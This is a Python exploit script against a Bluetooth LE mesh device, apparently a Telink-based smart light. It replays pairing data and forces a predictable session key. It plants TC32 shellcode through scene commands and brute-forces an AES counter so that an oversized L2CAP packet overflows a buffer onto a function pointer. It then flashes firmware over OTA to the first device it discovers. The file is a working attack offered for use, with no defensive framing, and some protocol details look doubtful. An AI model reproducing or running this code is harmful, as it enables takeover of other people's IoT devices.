import asyncio
import os
import struct
from bleak import BleakClient, BleakScanner
from Crypto.Cipher import AES

PAIRING_CHAR_UUID = "00010203-0405-0607-0809-0a0b0c0d1914"
COMMAND_CHAR_UUID = "00010203-0405-0607-0809-0a0b0c0d1912"
OTA_CHAR_UUID = "00010203-0405-0607-0809-0a0b0c0d1913"

# TC32 shellcode: tpush {lr}; tmovs r0, #0; tjl mesh_security_enable; tpop {pc}
SCENE_SHELLCODE_CHUNKS = [
    bytes([0x01, 0x32, 0x65, 0x00, 0xA0, 0x00, 0x46, 0xC0]),
    bytes([0x02, 0x32, 0x97, 0x91, 0x9B, 0x1E, 0x6D, 0x00]),
]


async def replay_pairing_auth(client: BleakClient) -> bytes:
    stored = await client.read_gatt_char(PAIRING_CHAR_UUID)
    if len(stored) >= 16:
        await client.write_gatt_char(PAIRING_CHAR_UUID, stored, response=True)
    return stored


async def force_predictable_session_key(client: BleakClient) -> bytes:
    prefix = b"\xaa" * 8
    bogus_proof = prefix + b"\xbb\xcc\xdd\xee\xff\x11\x22\x33"
    await client.write_gatt_char(PAIRING_CHAR_UUID, bogus_proof, response=True)
    return prefix + b"\x00" * 8


def find_keystream_for_fnptr(mac_prefix: bytes, session_key: bytes, orig_bytes: bytes, target_ptr: int):
    target_bytes = struct.pack("<I", target_ptr)
    for sno in range(0x1000000):
        iv = b"\x00" + mac_prefix[:4] + b"\x01" + sno.to_bytes(3, "big") + b"\x00" * 7
        keystream = AES.new(session_key, AES.MODE_ECB).encrypt(iv)
        if bytes(a ^ b for a, b in zip(orig_bytes, keystream[:4])) == target_bytes:
            return sno, iv
    return None


async def exploit_device(address: str, mac_prefix: bytes, fw_blob: bytes):
    async with BleakClient(address) as client:
        await replay_pairing_auth(client)
        session_key = await force_predictable_session_key(client)
        for scene_payload in SCENE_SHELLCODE_CHUNKS:
            pkt = b"\xc1\x02\x11" + scene_payload
            await client.write_gatt_char(COMMAND_CHAR_UUID, pkt, response=False)

        # Oversized L2CAP length triggers 230-byte decryption past DMA ring buffer
        sno_match = find_keystream_for_fnptr(mac_prefix, session_key, b"\x10\x42\x00\x00", 0x0007C000)
        if sno_match:
            sno, _ = sno_match
            l2cap_hdr = struct.pack("<HH", 0x00FE, 0x0004)
            overflow_pkt = l2cap_hdr + sno.to_bytes(3, "little") + b"\x00" * 16
            await client.write_gatt_char(COMMAND_CHAR_UUID, overflow_pkt, response=False)

        for offset in range(0, len(fw_blob), 16):
            chunk = fw_blob[offset : offset + 16]
            await client.write_gatt_char(OTA_CHAR_UUID, chunk, response=False)


if __name__ == "__main__":
    devices = asyncio.run(BleakScanner.discover(timeout=3.0))
    if devices:
        asyncio.run(exploit_device(devices[0].address, b"\x11\x22\x33\x44", os.urandom(64)))
